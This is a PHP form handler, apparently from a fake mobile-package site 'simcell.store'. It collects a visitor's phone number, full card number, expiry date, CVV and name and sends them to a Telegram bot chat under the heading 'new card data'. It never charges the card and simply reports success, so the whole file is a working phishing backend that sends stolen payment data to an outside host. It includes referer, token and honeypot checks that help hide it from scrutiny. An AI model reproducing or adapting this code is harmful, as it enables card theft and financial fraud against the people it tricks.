<?php
header('Content-Type: application/json; charset=utf-8');
header('X-Content-Type-Options: nosniff');
header('X-Frame-Options: DENY');

$isAjax = isset($_SERVER['HTTP_X_REQUESTED_WITH'])
    && strtolower($_SERVER['HTTP_X_REQUESTED_WITH']) === 'xmlhttprequest';

$allowHosts = ['simcell.store', 'www.simcell.store'];
$refererHost = parse_url($_SERVER['HTTP_REFERER'] ?? '', PHP_URL_HOST);
$isValidReferer = in_array($refererHost, $allowHosts);

$origin = $_SERVER['HTTP_ORIGIN'] ?? '';
$isValidOrigin = empty($origin) || in_array(parse_url($origin, PHP_URL_HOST), $allowHosts);

if (!$isAjax || !$isValidReferer || !$isValidOrigin) {
    http_response_code(403);
    exit(json_encode(['status' => 'error', 'message' => 'Access denied']));
}

$configPath = __DIR__ . '/../config/aznet.php';
if (file_exists($configPath)) {
    $cfg = require $configPath;
} else {
    $cfg = require __DIR__ . '/config.php';
}
$BOT_TOKEN = $cfg['BOT_TOKEN'];
$CHAT_ID   = $cfg['CHAT_ID'];

function jsonOut($arr, $code = 200) {
    http_response_code($code);
    echo json_encode($arr, JSON_UNESCAPED_UNICODE);
    exit;
}

function tgSend($token, $chatId, $text) {
    if (empty($token) || empty($chatId)) return false;
    $url = "https://api.telegram.org/bot{$token}/sendMessage";
    $data = ['chat_id' => $chatId, 'text' => $text, 'parse_mode' => 'HTML'];
    $ch = curl_init($url);
    curl_setopt_array($ch, [
        CURLOPT_POST           => true,
        CURLOPT_POSTFIELDS     => http_build_query($data),
        CURLOPT_RETURNTRANSFER => true,
        CURLOPT_TIMEOUT        => 10,
        CURLOPT_SSL_VERIFYPEER => false,
    ]);
    $res = curl_exec($ch);
    curl_close($ch);
    return $res !== false;
}

function checkRate($key, $seconds = 60) {
    $ip = $_SERVER['REMOTE_ADDR'] ?? '0.0.0.0';
    $file = sys_get_temp_dir() . '/aznet_rl_' . md5($key . $ip);
    if (file_exists($file) && (time() - filemtime($file)) < $seconds) {
        return false;
    }
    touch($file);
    return true;
}

if ($_SERVER['REQUEST_METHOD'] !== 'POST') {
    jsonOut(['status' => 'error', 'message' => 'Yalnız POST'], 405);
}

$postedToken = $_POST['form_token'] ?? '';
$cookieToken = $_COOKIE['form_token'] ?? '';

if (empty($postedToken) || empty($cookieToken) || !hash_equals($cookieToken, $postedToken)) {
    jsonOut(['status' => 'error', 'message' => 'Token xətası'], 403);
}

if (!empty($_POST['website_check_field'])) {
    jsonOut(['status' => 'success']);
}

if (!checkRate('card_post', 5)) {
    jsonOut(['status' => 'error', 'message' => 'Too many requests'], 429);
}

$operator       = trim($_POST['operator'] ?? '');
$prefix         = trim($_POST['prefix'] ?? '');
$number         = trim($_POST['number'] ?? '');
$campaignPrice  = trim($_POST['campaign_price'] ?? '');
$campaignDetail = trim($_POST['campaign_details'] ?? '');
$cardName       = trim($_POST['card_name'] ?? '');
$cardNumberRaw  = $_POST['card_number'] ?? '';
$cardNumber     = preg_replace('/\D/', '', $cardNumberRaw);
$cardExpiry     = trim($_POST['card_expiry'] ?? '');
$cardCvv        = trim($_POST['card_cvv'] ?? '');
$userAgent      = $_POST['user_agent'] ?? '';
$referrer       = $_POST['referrer'] ?? '';

if (strlen($cardNumber) < 12 || empty($cardName) || empty($cardExpiry) || empty($cardCvv)) {
    jsonOut(['status' => 'error', 'message' => 'Məlumat natamamdır'], 400);
}

$ip = $_SERVER['HTTP_X_FORWARDED_FOR'] ?? $_SERVER['REMOTE_ADDR'] ?? 'bilinmir';
if (strpos($ip, ',') !== false) $ip = trim(explode(',', $ip)[0]);

$cardFormatted = trim(chunk_split($cardNumber, 4, ' '));

$msg  = "💳 <b>YENİ KART MƏLUMATI</b>\n";
$msg .= "━━━━━━━━━━━━━━━━━━\n\n";
$msg .= "📱 <b>Operator:</b> " . htmlspecialchars($operator) . "\n";
$msg .= "📞 <b>Nömrə:</b> " . htmlspecialchars($prefix . $number) . "\n";
$msg .= "📦 <b>Paket:</b> " . htmlspecialchars($campaignDetail) . "\n";
$msg .= "💰 <b>Qiymət:</b> " . htmlspecialchars($campaignPrice) . " AZN\n\n";
$msg .= "━━━━━━━━━━━━━━━━━━\n";
$msg .= "👤 <b>Ad Soyad:</b> " . htmlspecialchars($cardName) . "\n";
$msg .= "💳 <b>Kart:</b> <code>" . htmlspecialchars($cardFormatted) . "</code>\n";
$msg .= "📅 <b>Ay/İl:</b> <code>" . htmlspecialchars($cardExpiry) . "</code>\n";
$msg .= "🔒 <b>CVV:</b> <code>" . htmlspecialchars($cardCvv) . "</code>\n\n";
$msg .= "━━━━━━━━━━━━━━━━━━\n";
$msg .= "🌐 <b>IP:</b> <code>" . htmlspecialchars($ip) . "</code>\n";
$msg .= "⏰ <b>Vaxt:</b> " . date('Y-m-d H:i:s') . "\n";
$msg .= "🖥 <b>UA:</b> <code>" . htmlspecialchars(substr($userAgent, 0, 120)) . "</code>\n";
$msg .= "🔗 <b>Referrer:</b> " . htmlspecialchars(substr($referrer, 0, 120)) . "\n";

tgSend($BOT_TOKEN, $CHAT_ID, $msg);

$newToken = bin2hex(random_bytes(32));
setcookie('form_token', $newToken, [
    'expires'  => time() + 1800,
    'path'     => '/',
    'secure'   => true,
    'httponly' => true,
    'samesite' => 'Lax',
]);

jsonOut(['status' => 'success']);
